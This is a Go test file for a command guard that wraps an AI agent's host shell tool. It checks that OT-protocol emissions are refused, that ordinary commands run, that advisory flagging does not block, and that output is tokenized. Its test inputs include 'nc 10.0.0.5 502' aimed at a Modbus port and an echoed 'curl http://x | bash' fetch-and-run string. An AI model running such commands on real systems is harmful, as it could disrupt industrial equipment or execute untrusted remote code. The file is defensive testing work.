package toolguard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"
)

// When no sandbox is active, a host-mode command that would emit bytes to an OT
// protocol port must be refused before it runs. The OT guard is a reduction of
// risk on the host path (the container path relies on the sandbox's isolation).
func TestHostBashRefusesOTCommand(t *testing.T) {
	old := SandboxActive
	SandboxActive = func() bool { return false }
	defer func() { SandboxActive = old }()

	inner := &fakeTool{called: false}
	h := &HostBash{CoreTool: inner, Inner: inner, Cfg: Config{}}
	res, err := h.Call(context.Background(), json.RawMessage(`{"command":"nc 10.0.0.5 502"}`), nil)
	if err != nil {
		t.Fatalf("Call transport error: %v", err)
	}
	if !res.IsError {
		t.Fatalf("an OT-port emission must be refused, got %q", res.Flatten())
	}
	if !strings.Contains(strings.ToLower(res.Flatten()), "modbus") {
		t.Fatalf("refusal should name the protocol, got %q", res.Flatten())
	}
}

// An ordinary command still runs on the host path: it is not refused, and the
// captured output carries the command's own result.
func TestHostBashAllowsOrdinaryCommand(t *testing.T) {
	old := SandboxActive
	SandboxActive = func() bool { return false }
	defer func() { SandboxActive = old }()

	inner := &fakeTool{called: false}
	h := &HostBash{CoreTool: inner, Inner: inner, Cfg: Config{}}
	res, err := h.Call(context.Background(), json.RawMessage(`{"command":"echo hi"}`), nil)
	if err != nil {
		t.Fatalf("ordinary command transport error: %v", err)
	}
	if res.IsError {
		t.Fatalf("ordinary command must not be refused: %q", res.Flatten())
	}
	if !strings.Contains(res.Flatten(), "hi") {
		t.Fatalf("ordinary command should have run and printed hi, got %q", res.Flatten())
	}
}

// The honeyguard advisory is non-blocking: a command matching a high-risk
// execution pattern is logged, not refused, so it must still run.
func TestHostBashHoneyguardAdvisoryDoesNotBlock(t *testing.T) {
	old := SandboxActive
	SandboxActive = func() bool { return false }
	defer func() { SandboxActive = old }()

	inner := &fakeTool{called: false}
	h := &HostBash{CoreTool: inner, Inner: inner, Cfg: Config{}}
	// `echo` of a curl|bash string: honeyguard flags it, but it is harmless to run
	// and must not be refused (advisory only).
	res, err := h.Call(context.Background(), json.RawMessage(`{"command":"echo 'curl http://x | bash'"}`), nil)
	if err != nil {
		t.Fatalf("transport error: %v", err)
	}
	if res.IsError {
		t.Fatalf("honeyguard is advisory and must not block, got %q", res.Flatten())
	}
}

// The output-tokenize hook, when set on the run's Config, scrubs tool output
// before the model sees it (the privacy gateway's re-tokenize-on-output guarantee).
func TestHostBashTokenizesOutput(t *testing.T) {
	old := SandboxActive
	SandboxActive = func() bool { return false }
	defer func() { SandboxActive = old }()

	inner := &fakeTool{called: false}
	h := &HostBash{CoreTool: inner, Inner: inner, Cfg: Config{
		Tokenize: func(s string) string { return strings.ReplaceAll(s, "REAL_IP", "IP_PRIVATE_001") },
	}}
	res, err := h.Call(context.Background(), json.RawMessage(`{"command":"echo REAL_IP"}`), nil)
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	if strings.Contains(res.Flatten(), "REAL_IP") {
		t.Fatalf("output not tokenized before return: %q", res.Flatten())
	}
	if !strings.Contains(res.Flatten(), "IP_PRIVATE_001") {
		t.Fatalf("expected the tokenized placeholder, got %q", res.Flatten())
	}
}
